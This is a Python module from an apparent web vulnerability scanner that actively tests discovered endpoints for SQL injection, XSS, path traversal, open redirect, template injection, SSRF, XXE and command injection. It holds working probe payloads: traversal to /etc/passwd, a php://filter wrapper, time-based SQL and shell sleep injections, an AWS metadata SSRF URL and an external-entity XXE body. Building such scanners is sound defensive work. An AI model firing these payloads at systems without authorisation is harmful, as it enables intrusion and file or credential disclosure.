"""
Dynamic Application Security Testing (DAST) Module.
Tests real parameterized endpoints and GET/POST HTML forms discovered by the crawler
using non-destructive canary reflection and error anomaly checks:
1. SQL Injection Error-Based Anomaly Detection
2. Reflected Input / Cross-Site Scripting (XSS) Canary
3. Local File Inclusion (LFI) Path Traversal Anomaly
4. Active Open Redirect Header Validation
"""

import re
import json
import time
import threading
import uuid
from concurrent.futures import as_completed
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse, quote

from core.config import DEFAULT_TIMEOUT
from core.concurrency import ScanThreadPool, ScanCancelled
from core.http_client import PersistentSession, managed_session, normalize_url, build_curl_reproducer
from core.ui import print_info, print_success, print_warning, print_danger, print_table, Colors

SQLI_ERROR_PATTERNS = [
    (re.compile(r"(SQL syntax.*MySQL|Warning.*mysql_|valid MySQL result|MySqlClient\.)", re.I), "MySQL"),
    (re.compile(r"(PostgreSQL.*ERROR|Warning.*\bpg_|valid PostgreSQL result|Npgsql\.|unterminated quoted string at or near)", re.I), "PostgreSQL"),
    (re.compile(r"(Driver.*SQL[\-\_\ ]*Server|OLE DB.*SQL Server|\bODBC SQL Server Driver|SQLServer JDBC)", re.I), "Microsoft SQL Server"),
    (re.compile(r"(SQLite/JDBCDriver|SQLite.Exception|System.Data.SQLite.SQLiteException|SQLITE_ERROR)", re.I), "SQLite"),
    (re.compile(r"(ORA-[0-9]{4,5}|Oracle error|Oracle.*Driver)", re.I), "Oracle DB"),
    (re.compile(r"(MongoError|BSONTypeError|CastError to ObjectId|SequelizeDatabaseError|PrismaClientKnownRequestError)", re.I), "ORM / NoSQL"),
]

XSS_CANARY = 'wsntnl<"\'789>'
XSS_CONTEXT_PROBE = 'wsx"a\'b<c>d'
LFI_PAYLOAD = "../../../../etc/passwd"
LFI_PAYLOADS = (
    ("../../../../etc/passwd", re.compile(r"root:.*:0:0:"), "Linux /etc/passwd"),
    ("....//....//....//....//etc/passwd", re.compile(r"root:.*:0:0:"), "Linux /etc/passwd (traversal filter bypass)"),
    ("..\\..\\..\\..\\windows\\win.ini", re.compile(r"\[fonts\]|\[extensions\]", re.I), "Windows win.ini"),
    ("php://filter/convert.base64-encode/resource=index.php", re.compile(r"PD9waHA"), "PHP filter base64 disclosure"),
)
LFI_PATTERN = re.compile(r"root:.*:0:0:")
REDIRECT_HOST = "ws-redirect-check.example"
REDIRECT_CANARY = f"https://{REDIRECT_HOST}"
_BODY_REDIRECT_RE = re.compile(
    r"""(?:window\.location(?:\.href)?\s*=\s*|location\.replace\(|http-equiv=["']?refresh["']?[^>]*content=["'][^"']*url=)[^"'\n>]*ws-redirect-check\.example""",
    re.I,
)

LFI_PARAM_HINTS = ("file", "path", "page", "doc", "view", "include", "template", "dir", "load")
REDIRECT_PARAM_HINTS = ("url", "redirect", "next", "return", "dest", "goto", "continue", "redir", "target")
SSRF_PARAM_HINTS = (
    "url", "uri", "link", "src", "dest", "target", "webhook", "callback",
    "endpoint", "feed", "fetch", "proxy", "host", "domain", "image", "avatar",
    "redirect", "next", "return",
)

# --- Blind / inference payloads ---------------------------------------------------------
# Delay (seconds) a time-based payload asks the backend to sleep. Kept small to stay
# non-destructive; detection re-confirms before reporting to avoid false positives from
# network jitter.
SLEEP_SECONDS = 5

# Time-based SQLi, one payload per common engine. {s} is the sleep duration.
SQLI_TIME_PAYLOADS = [
    "1' AND SLEEP({s})-- -",                      # MySQL
    "1' AND (SELECT 1 FROM PG_SLEEP({s}))-- -",    # PostgreSQL
    "1'; WAITFOR DELAY '0:0:{s}'-- -",             # MSSQL
    "1 AND SLEEP({s})",                            # MySQL numeric
]

# Boolean-based blind SQLi: a TRUE pair and a FALSE pair should produce clearly different
# responses when the parameter reaches a SQL query.
SQLI_BOOL_TRUE = "1' AND '1'='1"
SQLI_BOOL_FALSE = "1' AND '1'='2"

# SSTI: distinct arithmetic so a coincidental "49" in the page cannot cause a false hit.
SSTI_PROBES = [
    ("{{71*71}}", "5041"),      # Jinja2 / Twig
    ("${72*72}", "5184"),       # FreeMarker / JSP EL
    ("#{73*73}", "5329"),       # Ruby / some EL
    ("{73*73}", "5329"),
]

# Time-based OS command injection (sleep only — no data access or state change).
CMDI_TIME_PAYLOADS = [
    "; sleep {s}",
    "| sleep {s}",
    "`sleep {s}`",
    "$(sleep {s})",
    "& ping -n {s} 127.0.0.1",   # Windows fallback (~1s per count)
]


def _timed_send(session, vector, payload, follow_redirects=True):
    """Send a vector payload and return (resp, elapsed_seconds, desc)."""
    start = time.monotonic()
    resp, desc = _send_vector(session, vector, payload, follow_redirects=follow_redirects)
    return resp, time.monotonic() - start, desc


def inject_param(target_url: str, param_name: str, payload: str) -> str:
    """Replace or insert a query parameter value in target_url."""
    parsed = urlparse(target_url)
    qs = parse_qs(parsed.query, keep_blank_values=True)
    qs[param_name] = [payload]
    new_query = urlencode(qs, doseq=True)
    return urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))


def _send_vector(session: PersistentSession, vector: dict, payload: str, follow_redirects: bool = True):
    """Send a GET query, POST form, or JSON API body payload for a single audit vector."""
    method = vector["method"]
    param = vector["param"]
    base_url = vector["url"]
    content_type = vector.get("content_type", "form")

    if content_type == "path":
        tpl = vector.get("url_template") or ""
        encoded = quote(str(payload), safe="")
        if tpl and f"{{{param}}}" in tpl:
            target_url = tpl.replace(f"{{{param}}}", encoded)
        else:
            parsed = urlparse(base_url)
            parts = parsed.path.rstrip("/").split("/")
            if len(parts) > 1:
                parts[-1] = encoded
            new_path = "/".join(parts) or "/"
            target_url = urlunparse((parsed.scheme, parsed.netloc, new_path, parsed.params, parsed.query, parsed.fragment))
        resp = session.request(method, target_url, follow_redirects=follow_redirects)
        return resp, f"{method} {target_url} [path:{param}]"

    if content_type == "json" and method in ("POST", "PUT", "PATCH"):
        json_data = dict(vector.get("sibling_fields", {}))
        json_data[param] = payload
        body = json.dumps(json_data)
        headers = {"Content-Type": "application/json", "Accept": "application/json"}
        resp = session.request(method, base_url, headers=headers, body=body, follow_redirects=follow_redirects)
        return resp, f"{method} {base_url} [json:{param}]"

    if method == "POST":
        form_data = dict(vector.get("sibling_fields", {}))
        form_data[param] = payload
        body = urlencode(form_data)
        headers = {"Content-Type": "application/x-www-form-urlencoded"}
        resp = session.request("POST", base_url, headers=headers, body=body, follow_redirects=follow_redirects)
        return resp, f"POST {base_url} [{param}]"

    test_url = inject_param(base_url, param, payload)
    resp = session.request("GET", test_url, follow_redirects=follow_redirects)
    return resp, test_url


def test_vector_sqli(session: PersistentSession, vector: dict):
    """Test a vector for database/ORM/NoSQL syntax error anomalies across quote variants."""
    for probe in ("'", '"', "')", "'))"):
        try:
            resp, target_desc = _send_vector(session, vector, probe)
            if resp.get("status") in (403, 406):
                return {"_waf_blocked": True}
            for pattern, db_name in SQLI_ERROR_PATTERNS:
                if pattern.search(resp["body"]):
                    return {
                        "vulnerable": True,
                        "type": "SQL Injection (Error-Based)",
                        "severity": "CRITICAL",
                        "method": vector["method"],
                        "param": vector["param"],
                        "evidence": f"Leaked {db_name} syntax error with probe '{probe}' in response body",
                        "url": target_desc,
                    }
        except Exception:
            continue
    return None


def _detect_xss_context(body: str) -> str:
    """Detect whether XSS_CONTEXT_PROBE broke out of HTML tag, attribute, or JS string context."""
    if not body:
        return ""
    if XSS_CONTEXT_PROBE in body:
        return "Unescaped HTML reflection (`<c>` and quotes unescaped)"
    if re.search(r'<[a-zA-Z0-9_-]+[^>]*=\s*"[^"\n>]*wsx"a', body):
        return "Unescaped double-quote breakout inside HTML attribute"
    if re.search(r"<[a-zA-Z0-9_-]+[^>]*=\s*'[^'\n>]*wsx[^'\n<]{0,12}'b", body):
        return "Unescaped single-quote breakout inside HTML attribute"
    if re.search(r'<script[^>]*>[^<]*(?:"[^"\n<]*wsx"a|\'[^\'\n<]*wsx[^\'\n<]{0,12}\'b)', body, re.I | re.S):
        return "Unescaped quote reflection inside inline <script> JS context"
    return ""


def _confirm_param_reflection(session: PersistentSession, vector: dict) -> tuple:
    """Re-request the vector with a fresh random alnum marker to confirm the parameter CAUSALLY
    reflects caller input (kills non-causal / cached / pre-existing-string false positives).

    Returns (confirmed: bool, snippet: str).
    """
    marker = "wsr" + uuid.uuid4().hex[:12]
    try:
        resp, _desc = _send_vector(session, vector, marker)
    except Exception:
        return False, ""
    body = resp.get("body", "") or ""
    ctype = resp["headers_lower"].get("content-type", "text/html").lower()
    is_html = "html" in ctype or not ctype
    if is_html and marker in body:
        idx = body.find(marker)
        snippet = body[max(0, idx - 40):idx + len(marker) + 40]
        return True, snippet.replace("\n", " ").strip()
    return False, ""


def test_vector_xss(session: PersistentSession, vector: dict):
    """Test a vector for unescaped HTML canary reflection or context-aware XSS breakout."""
    try:
        resp, target_desc = _send_vector(session, vector, XSS_CANARY)
        if resp.get("status") in (403, 406):
            return {"_waf_blocked": True}
        content_type = resp["headers_lower"].get("content-type", "text/html").lower()
        is_html = "html" in content_type or not content_type
        if XSS_CANARY in resp["body"] and is_html:
            confirmed, snippet = _confirm_param_reflection(session, vector)
            if not confirmed:
                return None  # non-causal / transient reflection — suppress false positive
            return {
                "vulnerable": True,
                "type": "Reflected Cross-Site Scripting (XSS)",
                "severity": "HIGH",
                "method": vector["method"],
                "param": vector["param"],
                "evidence": f"Raw canary '{XSS_CANARY}' reflected unescaped in HTML response (confirmed via random-marker re-request)",
                "evidence_snippet": snippet,
                "url": target_desc,
                "confidence": "confirmed",
            }

        # Context-aware fallback when '<' was encoded or WAF stripped the primary canary
        if is_html:
            c_resp, c_desc = _send_vector(session, vector, XSS_CONTEXT_PROBE)
            c_ctype = c_resp["headers_lower"].get("content-type", "text/html").lower()
            if "html" in c_ctype or not c_ctype:
                ctx_reason = _detect_xss_context(c_resp.get("body", ""))
                if ctx_reason:
                    confirmed, snippet = _confirm_param_reflection(session, vector)
                    if not confirmed:
                        return None  # context breakout not causally confirmed — suppress false positive
                    return {
                        "vulnerable": True,
                        "type": "Reflected Cross-Site Scripting (XSS)",
                        "severity": "HIGH",
                        "method": vector["method"],
                        "param": vector["param"],
                        "evidence": ctx_reason,
                        "evidence_snippet": snippet,
                        "url": c_desc,
                        "confidence": "confirmed",
                    }
    except Exception:
        pass
    return None


def test_vector_lfi(session: PersistentSession, vector: dict):
    """Test file/path-related parameters for multi-OS Path Traversal / LFI & wrapper leaks."""
    param = vector["param"]
    if not any(k in param.lower() for k in LFI_PARAM_HINTS):
        return None
    for payload, pattern, desc_label in LFI_PAYLOADS:
        try:
            resp, target_desc = _send_vector(session, vector, payload)
            if pattern.search(resp["body"]):
                return {
                    "vulnerable": True,
                    "type": "Path Traversal / LFI",
                    "severity": "CRITICAL",
                    "method": vector["method"],
                    "param": param,
                    "evidence": f"Matched {desc_label} signature in response",
                    "url": target_desc,
                }
        except Exception:
            continue
    return None


def _is_external_canary_redirect(location: str) -> bool:
    loc = (location or "").strip()
    if not loc:
        return False
    parsed = urlparse(loc if "://" in loc or loc.startswith("//") else "")
    host = (parsed.hostname or "").lower()
    return host == REDIRECT_HOST or host.endswith("." + REDIRECT_HOST)


def test_vector_open_redirect(session: PersistentSession, vector: dict):
    """Test redirect-like parameters across direct, protocol-relative, and @-bypass variants."""
    param = vector["param"]
    if not any(k in param.lower() for k in REDIRECT_PARAM_HINTS):
        return None
    target_host = urlparse(vector["url"]).hostname or "trusted.local"
    probes = (
        REDIRECT_CANARY,
        f"//{REDIRECT_HOST}",
        f"https://{target_host}@{REDIRECT_HOST}",
    )
    for probe in probes:
        try:
            resp, target_desc = _send_vector(session, vector, probe, follow_redirects=False)
            location = resp["headers_lower"].get("location", "").strip()
            if resp["status"] in (301, 302, 303, 307, 308) and _is_external_canary_redirect(location):
                return {
                    "vulnerable": True,
                    "type": "Open Redirect",
                    "severity": "MEDIUM",
                    "method": vector["method"],
                    "param": param,
                    "evidence": f"Redirected externally to Location: {location}",
                    "url": target_desc,
                }
            if resp["status"] == 200 and _BODY_REDIRECT_RE.search(resp.get("body", "")):
                return {
                    "vulnerable": True,
                    "type": "Open Redirect",
                    "severity": "MEDIUM",
                    "method": vector["method"],
                    "param": param,
                    "evidence": "Client-side JS/meta redirect reflected external canary domain",
                    "url": target_desc,
                }
        except Exception:
            continue
    return None


def test_vector_ssrf_inband(session: PersistentSession, vector: dict):
    """Test URL/webhook-like parameters for non-destructive AWS IMDSv1 metadata SSRF."""
    param = vector["param"]
    if not any(k in param.lower() for k in SSRF_PARAM_HINTS):
        return None
    try:
        base_resp, _ = _send_vector(session, vector, "https://ws-ssrf-baseline.invalid/")
        base_body = base_resp.get("body", "")
        if "ami-id" in base_body and "instance-id" in base_body:
            return None
        imds_url = "http://169.254.169.254/latest/meta-data/"
        resp, desc = _send_vector(session, vector, imds_url)
        body = resp.get("body", "")
        if "ami-id" in body and "instance-id" in body:
            return {
                "vulnerable": True,
                "type": "Server-Side Request Forgery (SSRF - Cloud Metadata)",
                "severity": "CRITICAL",
                "method": vector["method"],
                "param": param,
                "evidence": "Response exposed AWS IMDS metadata keys (ami-id, instance-id)",
                "url": desc,
                "confidence": "confirmed",
            }
    except Exception:
        pass
    return None


def _run_oast_dast_checks(session: PersistentSession, vectors: list, oast_client, record_fn, cancel_event=None):
    """Run batch OAST Blind SSRF and Blind XXE checks and correlate async callbacks."""
    if oast_client is None or not oast_client.enabled:
        return 0

    probe_map = {}

    # 1. Blind SSRF (prioritize SSRF-named params first, bounded to 20 vectors)
    ssrf_candidates = [v for v in vectors if any(h in v["param"].lower() for h in SSRF_PARAM_HINTS)]
    other_candidates = [v for v in vectors if v not in ssrf_candidates]
    for vec in (ssrf_candidates + other_candidates)[:20]:
        if cancel_event is not None and cancel_event.is_set():
            break
        desc = f"{vec['method']} {vec['url']} [{vec['param']}]"
        token, cb_url = oast_client.register_probe(
            "Server-Side Request Forgery (Blind OAST)",
            desc,
            meta={"vector": vec, "severity": "HIGH", "type": "Server-Side Request Forgery (Blind OAST)"},
        )
        probe_map[token] = (vec, cb_url)
        try:
            _send_vector(session, vec, cb_url, follow_redirects=False)
        except ScanCancelled:
            raise
        except Exception:
            pass

    # 2. Blind XXE on distinct POST/PUT/PATCH endpoints (bounded to 10 endpoints)
    seen_xxe_urls = set()
    for vec in vectors:
        if cancel_event is not None and cancel_event.is_set():
            break
        if vec["method"] not in ("POST", "PUT", "PATCH"):
            continue
        ep_url = vec["url"]
        if ep_url in seen_xxe_urls:
            continue
        seen_xxe_urls.add(ep_url)
        if len(seen_xxe_urls) > 10:
            break
        token, cb_url = oast_client.register_probe(
            "XML External Entity Injection (Blind XXE)",
            f"{vec['method']} {ep_url}",
            meta={"vector": {**vec, "param": "xml_body"}, "severity": "CRITICAL", "type": "XML External Entity Injection (Blind XXE)"},
        )
        xxe_body = f'<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE ws [<!ENTITY xxe SYSTEM "{cb_url}">]><root>&xxe;</root>'
        probe_map[token] = ({**vec, "param": "xml_body"}, cb_url)
        try:
            session.request(
                vec["method"],
                ep_url,
                headers={"Content-Type": "application/xml", "Accept": "application/xml, */*"},
                body=xxe_body,
                follow_redirects=False,
            )
        except ScanCancelled:
            raise
        except Exception:
            pass

    hits = oast_client.poll_hits(wait_seconds=1.0)
    for hit in hits:
        token = hit.get("token")
        if token not in probe_map:
            continue
        vec, cb_url = probe_map[token]
        meta = hit.get("meta") or {}
        finding = {
            "vulnerable": True,
            "type": meta.get("type", hit.get("kind", "OAST Callback")),
            "severity": meta.get("severity", "HIGH"),
            "method": vec["method"],
            "param": vec["param"],
            "evidence": f"{hit.get('hit_detail')} (callback: {cb_url})",
            "url": vec["url"],
            "confidence": "confirmed",
            "poc_curl": build_curl_reproducer(vec["method"], vec["url"]),
        }
        record_fn(finding, vec)
    return len(probe_map)


def test_vector_sqli_time(session: PersistentSession, vector: dict):
    """Time-based blind SQLi: payload delays the response, confirmed by a re-test.

    A single slow response can be jitter, so we only report when BOTH the initial injection
    and a confirmation injection are slow while a benign request stays fast."""
    try:
        base_resp, base_time, _ = _timed_send(session, vector, "1")
        if base_time > SLEEP_SECONDS * 0.6:
            return None  # baseline already slow → timing signal unreliable
        threshold = max(base_time + SLEEP_SECONDS * 0.6, SLEEP_SECONDS * 0.6)

        for tpl in SQLI_TIME_PAYLOADS:
            payload = tpl.format(s=SLEEP_SECONDS)
            _, elapsed, desc = _timed_send(session, vector, payload)
            if elapsed < threshold:
                continue
            # Confirmation: repeat once; a real injection delays consistently.
            _, confirm, _ = _timed_send(session, vector, payload)
            if confirm >= threshold:
                return {
                    "vulnerable": True,
                    "type": "SQL Injection (Blind Time-Based)",
                    "severity": "CRITICAL",
                    "method": vector["method"],
                    "param": vector["param"],
                    "evidence": f"Response delayed ~{elapsed:.1f}s/{confirm:.1f}s vs baseline {base_time:.1f}s",
                    "url": desc,
                    "confidence": "confirmed",
                }
    except Exception:
        pass
    return None


def test_vector_sqli_boolean(session: PersistentSession, vector: dict):
    """Boolean-based blind SQLi: TRUE vs FALSE conditions yield materially different pages."""
    try:
        true_resp, _ = _send_vector(session, vector, SQLI_BOOL_TRUE)
        false_resp, _ = _send_vector(session, vector, SQLI_BOOL_FALSE)
        if true_resp["status"] >= 500 or false_resp["status"] >= 500:
            return None
        len_true, len_false = len(true_resp["body"]), len(false_resp["body"])
        larger = max(len_true, len_false) or 1
        diff_ratio = abs(len_true - len_false) / larger
        status_differs = true_resp["status"] != false_resp["status"]
        # TRUE should resemble a normal page; FALSE should differ noticeably.
        if (status_differs or diff_ratio >= 0.30) and true_resp["status"] < 400:
            # Confirm the difference is condition-driven, not random, by repeating FALSE.
            false2, _ = _send_vector(session, vector, SQLI_BOOL_FALSE)
            if abs(len(false2["body"]) - len_false) / (max(len_false, 1)) <= 0.1:
                return {
                    "vulnerable": True,
                    "type": "SQL Injection (Blind Boolean-Based)",
                    "severity": "HIGH",
                    "method": vector["method"],
                    "param": vector["param"],
                    "evidence": f"TRUE/FALSE responses differ (status {true_resp['status']}/{false_resp['status']}, "
                                f"len {len_true}/{len_false})",
                    "url": inject_param(vector['url'], vector['param'], SQLI_BOOL_TRUE) if vector['method'] == 'GET' else vector['url'],
                    "confidence": "likely",
                }
    except Exception:
        pass
    return None


def test_vector_ssti(session: PersistentSession, vector: dict):
    """Server-Side Template Injection: arithmetic payload evaluates server-side."""
    try:
        for payload, expected in SSTI_PROBES:
            resp, desc = _send_vector(session, vector, payload)
            if expected in resp["body"] and payload not in resp["body"]:
                # The literal payload is gone but its evaluated result is present → executed.
                return {
                    "vulnerable": True,
                    "type": "Server-Side Template Injection (SSTI)",
                    "severity": "CRITICAL",
                    "method": vector["method"],
                    "param": vector["param"],
                    "evidence": f"Template expression '{payload}' evaluated to '{expected}' in response",
                    "url": desc,
                    "confidence": "confirmed",
                }
    except Exception:
        pass
    return None


def test_vector_cmd_injection(session: PersistentSession, vector: dict):
    """Time-based OS command injection (sleep only, non-destructive, re-confirmed)."""
    try:
        _, base_time, _ = _timed_send(session, vector, "1")
        if base_time > SLEEP_SECONDS * 0.6:
            return None
        threshold = max(base_time + SLEEP_SECONDS * 0.6, SLEEP_SECONDS * 0.6)
        for tpl in CMDI_TIME_PAYLOADS:
            payload = tpl.format(s=SLEEP_SECONDS)
            _, elapsed, desc = _timed_send(session, vector, payload)
            if elapsed < threshold:
                continue
            _, confirm, _ = _timed_send(session, vector, payload)
            if confirm >= threshold:
                return {
                    "vulnerable": True,
                    "type": "OS Command Injection (Time-Based)",
                    "severity": "CRITICAL",
                    "method": vector["method"],
                    "param": vector["param"],
                    "evidence": f"Command delay ~{elapsed:.1f}s/{confirm:.1f}s vs baseline {base_time:.1f}s",
                    "url": desc,
                    "confidence": "confirmed",
                }
    except Exception:
        pass
    return None


def _build_audit_vectors(
    target_url: str,
    discovered_params: list = None,
    discovered_endpoints: list = None,
    discovered_forms: list = None,
    extra_urls: list = None,
    api_vectors: list = None,
) -> list:
    """Build deduplicated list of (method, url, param, sibling_fields, content_type) audit vectors."""
    vectors = []
    seen = set()

    def add_vector(method: str, url: str, param: str, siblings: dict = None, content_type: str = "form"):
        parsed = urlparse(url)
        key = (method.upper(), parsed.path or "/", param, content_type)
        if key not in seen:
            seen.add(key)
            vectors.append({
                "method": method.upper(),
                "url": url,
                "param": param,
                "sibling_fields": siblings or {},
                "content_type": content_type,
            })

    # 0. Structured API vectors discovered from OpenAPI / Swagger schemas
    for av in list(api_vectors or [])[:40]:
        if av.get("url") and av.get("param"):
            add_vector(
                av.get("method", "POST"),
                av["url"],
                av["param"],
                siblings=av.get("sibling_fields") or {},
                content_type=av.get("content_type", "json"),
            )

    # 1. Real parameterized endpoints discovered by crawler (+ historical URLs from Wayback)
    for ep in list(discovered_endpoints or [])[:20] + list(extra_urls or [])[:40]:
        qs = parse_qs(urlparse(ep).query, keep_blank_values=True)
        for param in qs:
            add_vector("GET", ep, param)

    # 2. Real HTML forms discovered by crawler (GET & POST)
    for form in (discovered_forms or [])[:15]:
        action = form.get("action") or target_url
        method = form.get("method", "GET").upper()
        inputs = form.get("inputs", [])
        siblings = {inp["name"]: "test" for inp in inputs if inp.get("name")}
        for inp in inputs:
            name = inp.get("name")
            if name:
                add_vector(method, action, name, siblings=siblings)

    # 3. Fallback / standalone parameters on root target_url
    covered_params = {v["param"] for v in vectors}
    for param in (discovered_params or []):
        if param not in covered_params:
            add_vector("GET", target_url, param)

    # Only probe generic root parameters when no real vectors were found by crawler/API
    if not vectors:
        default_test_params = ["id", "q", "search", "page", "file", "url", "user", "redirect", "view"]
        for param in default_test_params:
            add_vector("GET", target_url, param)

    return vectors


# Fast, single-request-ish checks run on every vector.
FAST_CHECKS = (
    test_vector_sqli, test_vector_xss, test_vector_lfi, test_vector_open_redirect,
    test_vector_sqli_boolean, test_vector_ssti,
)
# Time-based checks are slow (each sleeps the backend) and re-confirm, so they run only
# on a capped number of distinct vectors unless disabled.
BLIND_CHECKS = (test_vector_sqli_time, test_vector_cmd_injection)


def run_dast_audit(
    target_url: str,
    discovered_params: list = None,
    discovered_endpoints: list = None,
    discovered_forms: list = None,
    extra_urls: list = None,
    api_vectors: list = None,
    proxy: str = None,
    session: PersistentSession = None,
    timeout: float = DEFAULT_TIMEOUT,
    threads: int = 8,
    enable_blind: bool = True,
    blind_vector_limit: int = 12,
    oast_client=None,
    cancel_event=None,
):
    """Main runner for DAST active vulnerability audit across discovered endpoints, forms & JSON APIs.

    Fast checks run concurrently via ScanThreadPool; timing-sensitive blind checks stay
    sequential on a bounded set of vectors so latency measurements remain accurate."""
    target_url = normalize_url(target_url)
    print_info(f"Initiating Active DAST Injection Audit on: {Colors.BOLD}{target_url}{Colors.RESET}")

    vectors = _build_audit_vectors(
        target_url,
        discovered_params,
        discovered_endpoints,
        discovered_forms,
        extra_urls,
        api_vectors=api_vectors,
    )
    types_label = "SQLi (error/boolean/time), XSS, LFI, Open Redirect, SSTI, SSRF, Command Injection"
    if oast_client is not None and oast_client.enabled:
        types_label += ", OAST Blind SSRF/XXE"
    print_info(f"Testing {len(vectors)} parameter vectors across {types_label}...")

    findings = []
    found_keys = set()  # (type, method, path, param) dedup per endpoint
    rec_lock = threading.Lock()

    def record(res, vector):
        v_path = urlparse(vector["url"]).path or "/"
        key = (res["type"], res["method"], v_path, res["param"])
        if "poc_curl" not in res:
            if res.get("method") == "GET" and str(res.get("url", "")).startswith(("http://", "https://")):
                res["poc_curl"] = build_curl_reproducer("GET", res["url"])
            else:
                res["poc_curl"] = build_curl_reproducer(vector["method"], vector["url"])
        with rec_lock:
            if key in found_keys:
                return
            found_keys.add(key)
            findings.append(res)
        sev = res["severity"]
        msg = f"[{sev}] {res['type']} ({res['method']} param '{res['param']}') -> {res['url']}"
        (print_danger if sev == "CRITICAL" else print_warning)(msg)

    blind_budget = blind_vector_limit if enable_blind else 0
    blind_seen_keys = set()

    with managed_session(session, timeout=max(timeout, SLEEP_SECONDS + 3), proxy_url=proxy,
                         cancel_event=cancel_event) as sess:
        # Phase 1: Concurrent fast checks across all vectors
        def _run_fast_vector(vec):
            hits = []
            waf_blocks = 0
            for check_fn in FAST_CHECKS:
                if cancel_event is not None and cancel_event.is_set():
                    break
                try:
                    res = check_fn(sess, vec)
                    if res:
                        if res.get("_waf_blocked"):
                            waf_blocks += 1
                            if waf_blocks >= 2:
                                break
                            continue
                        hits.append(res)
                except ScanCancelled:
                    break
            return vec, hits

        fast_workers = max(1, min(int(threads or 1), 8, max(1, len(vectors))))
        with ScanThreadPool(max_workers=fast_workers, cancel_event=cancel_event) as pool:
            futures = [pool.submit(_run_fast_vector, v) for v in vectors]
            for fut in as_completed(futures):
                if cancel_event is not None and cancel_event.is_set():
                    break
                try:
                    item = fut.result()
                except ScanCancelled:
                    break
                if not item:
                    continue
                vec, hits = item
                for h in hits:
                    record(h, vec)

        # Phase 2: Sequential timing-isolated blind checks & bounded SSRF IMDS probe
        ssrf_budget = 10
        for vector in vectors:
            if cancel_event is not None and cancel_event.is_set():
                break
            if ssrf_budget <= 0:
                break
            if any(h in vector["param"].lower() for h in SSRF_PARAM_HINTS):
                ssrf_budget -= 1
                try:
                    res = test_vector_ssrf_inband(sess, vector)
                    if res:
                        record(res, vector)
                except ScanCancelled:
                    break

        if blind_budget > 0:
            for vector in vectors:
                if cancel_event is not None and cancel_event.is_set():
                    break
                bkey = (urlparse(vector["url"]).path or "/", vector["param"])
                if blind_budget <= 0 or bkey in blind_seen_keys:
                    continue
                blind_seen_keys.add(bkey)
                blind_budget -= 1
                for check_fn in BLIND_CHECKS:
                    if cancel_event is not None and cancel_event.is_set():
                        break
                    try:
                        res = check_fn(sess, vector)
                        if res:
                            record(res, vector)
                    except ScanCancelled:
                        break

        # Phase 3: Out-of-Band (OAST) Blind SSRF & Blind XXE when OAST listener/server active
        if oast_client is not None and oast_client.enabled:
            _run_oast_dast_checks(sess, vectors, oast_client, record, cancel_event=cancel_event)

    sev_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}
    findings.sort(key=lambda x: sev_order.get(x["severity"], 4))

    print("\n")
    if findings:
        print_danger(f"DAST Audit identified {len(findings)} active vulnerabilities:")
        rows = [[f["severity"], f["method"], f["type"], f["param"], f["evidence"][:42]] for f in findings]
        print_table(["Severity", "Method", "Vulnerability Type", "Parameter", "Evidence"], rows)
    else:
        print_success("No direct reflection, redirect, traversal, SQL/template/command anomalies observed.")

    return {
        "vectors_tested": len(vectors),
        "blind_tested": len(blind_seen_keys),
        "parameters_tested": sorted({v["param"] for v in vectors}),
        "total_vulnerabilities": len(findings),
        "findings": findings,
    }
